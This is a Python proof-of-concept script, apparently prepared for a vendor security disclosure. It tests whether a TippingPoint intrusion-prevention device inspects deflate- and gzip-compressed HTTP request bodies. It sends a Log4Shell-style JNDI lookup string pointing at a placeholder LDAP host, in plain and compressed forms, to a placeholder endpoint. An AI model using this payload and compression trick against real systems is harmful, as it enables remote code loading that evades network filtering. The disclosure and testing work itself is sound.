#!/usr/bin/env python3
"""Minimal PoC for a potential TippingPoint deflate inspection gap.

This script sends four equivalent HTTP POST requests to the same endpoint:
1. JNDI deflate-compressed body
2. Safe plaintext body
3. JNDI plaintext body
4. JNDI gzip-compressed body

Submitted to Trend Micro PSIRT on 2026-03-26.
Related test case: TC-18 (Compressed Body Inspection)

Use only on systems you are explicitly authorized to test.
"""

import gzip
import http.client
import time
import zlib

# --- Edit these values for your authorized test target ---
TARGET = "target.example.com"
PORT = 80
PATH = "/endpoint"

JNDI_BODY = b"user=${jndi:ldap://test.example.com/a}"
SAFE_BODY = b"user=hello"


def send(label, body, headers=None):
    if headers is None:
        headers = {}

    headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
    conn = http.client.HTTPConnection(TARGET, PORT, timeout=16)
    started = time.time()

    try:
        conn.request("POST", PATH, body=body, headers=headers)
        response = conn.getresponse()
        status = response.status
    except Exception:
        status = "timeout"
    finally:
        elapsed = round(time.time() - started, 2)
        print(f"[{label:>22s}]  {status}  ({elapsed}s)")
        conn.close()


def main():
    send(
        "jndi_deflate",
        zlib.compress(JNDI_BODY),
        {"Content-Encoding": "deflate"},
    )
    send("safe_plain", SAFE_BODY)
    send("jndi_plain", JNDI_BODY)
    send("jndi_gzip", gzip.compress(JNDI_BODY), {"Content-Encoding": "gzip"})


if __name__ == "__main__":
    main()
